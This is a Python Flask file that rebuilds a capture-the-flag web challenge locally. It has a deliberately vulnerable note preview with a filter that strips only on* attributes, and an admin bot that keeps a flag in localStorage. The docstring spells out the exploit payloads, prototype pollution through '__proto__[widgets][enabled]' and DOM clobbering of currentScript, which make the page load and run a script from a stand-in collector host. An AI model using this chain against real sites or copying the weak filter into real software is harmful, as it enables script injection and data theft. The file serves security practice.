"""
SnipStash — faithful local rebuild of the black-box challenge.

Architecture (from miauzxw's writeup):
  - Flask app serves /?note=<html>; the server injects the note HTML into the
    page BEFORE two nonced <script> tags. CSP:
        default-src 'none'; script-src 'nonce-...' 'strict-dynamic';
        style-src 'unsafe-inline'; img-src *; connect-src 'self'; base-uri 'none'
  - filter only strips on*= attributes; name/id/input/form survive.
  - /assets/app.bundle.js: webpack-style bundle (DOMPurify bundled but unused),
    jQuery-like path setter that污染 Object.prototype via __proto__[..][..],
    a widget branch that loads chunk 303, and webpack's automatic publicPath
    derived from document.currentScript (clobberable by <img name=currentScript>).
  - /widgets.json returns fixed JSON.
  - /report posts a URL to the admin bot; the bot's localStorage holds the flag.
  - exfiltration over img-src * (any host).

The exploit: <input name="__proto__[widgets][enabled]" value="1">
             <img name="currentScript" src="https://<collector>/x/y">
-> prototype pollution makes {}.widgets.enabled truthy, currentScript makes
   webpack publicPath = collector host, the nonced bundle creates a <script>
   src=<collector>/x/widget.chunk.js, strict-dynamic runs it on the app origin.
"""
import os, json, base64, threading, time
from flask import Flask, request, make_response, Response

FLAG = os.environ.get("FLAG", '{"flag":"flag{local_placeholder_snipstash}"}')

app = Flask(__name__)
NONCE = "diS9O8AnGCfTCQlgWuHM5A=="
BOT_ENABLED = os.environ.get("BOT_ENABLED", "1") == "1"


def csp():
    return (f"default-src 'none'; script-src 'nonce-{NONCE}' 'strict-dynamic'; "
            "style-src 'unsafe-inline'; img-src *; connect-src 'self'; base-uri 'none'")


def filter_note(note: str) -> str:
    """Mimic the black-box filter: remove only on* attributes."""
    import re
    return re.sub(r'\s+on[a-z]+\s*=\s*("[^"]*"|\'[^\']*\'|[^\s>]+)', '', note, flags=re.I)


@app.get("/")
def index():
    note = request.args.get("note", "")
    preview = filter_note(note)
    # NOTE injected BEFORE the two nonced scripts — the order is the vulnerability.
    html = f"""<!doctype html><html><head><title>SnipStash</title>
<meta http-equiv="Content-Security-Policy" content="{csp()}"></head><body>
<h1>SnipStash</h1>
<div id="preview">{preview}</div>
<div id="widgets"></div>
<form id="report-form" action="/report" method="post">
  <input name="url" placeholder="url to report"><button>report</button>
</form>
<script nonce="{NONCE}">window.__NONCE="{NONCE}";</script>
<script nonce="{NONCE}" src="/assets/app.bundle.js"></script>
</body></html>"""
    r = make_response(html)
    r.headers["Content-Security-Policy"] = csp()
    return r


@app.get("/assets/app.bundle.js")
def bundle():
    js = open(os.path.join(app.root_path, "static/js/app.bundle.js"), encoding="utf-8").read()
    return Response(js, mimetype="application/javascript")


@app.get("/assets/report.js")
def report_js():
    return Response("// report helper (client just copies ?note to textarea)", mimetype="application/javascript")


@app.get("/widgets.json")
def widgets():
    return Response('{"title":"Widgets","items":[]}', mimetype="application/json")


@app.post("/report")
def report():
    url = request.form.get("url", "") or (request.get_json(silent=True) or {}).get("url", "")
    if BOT_ENABLED and url:
        threading.Thread(target=_bot_visit, args=(url,), daemon=True).start()
    return "visiting shortly"


def _bot_visit(url):
    time.sleep(1)
    try:
        from playwright.sync_api import sync_playwright
        with sync_playwright() as p:
            b = p.chromium.launch(headless=True)
            ctx = b.new_context()
            ctx.add_init_script(f"localStorage.setItem('flag', {json.dumps(FLAG)});")
            page = ctx.new_page()
            try:
                page.goto(url, wait_until="domcontentloaded", timeout=12000)
                page.wait_for_timeout(4000)
            finally:
                b.close()
    except Exception:
        # Playwright optional: a headless visit isn't required to validate the
        # XSS chain locally (you can run the chunk against your own browser).
        pass


if __name__ == "__main__":
    app.run(host="0.0.0.0", port=8000, threaded=True)
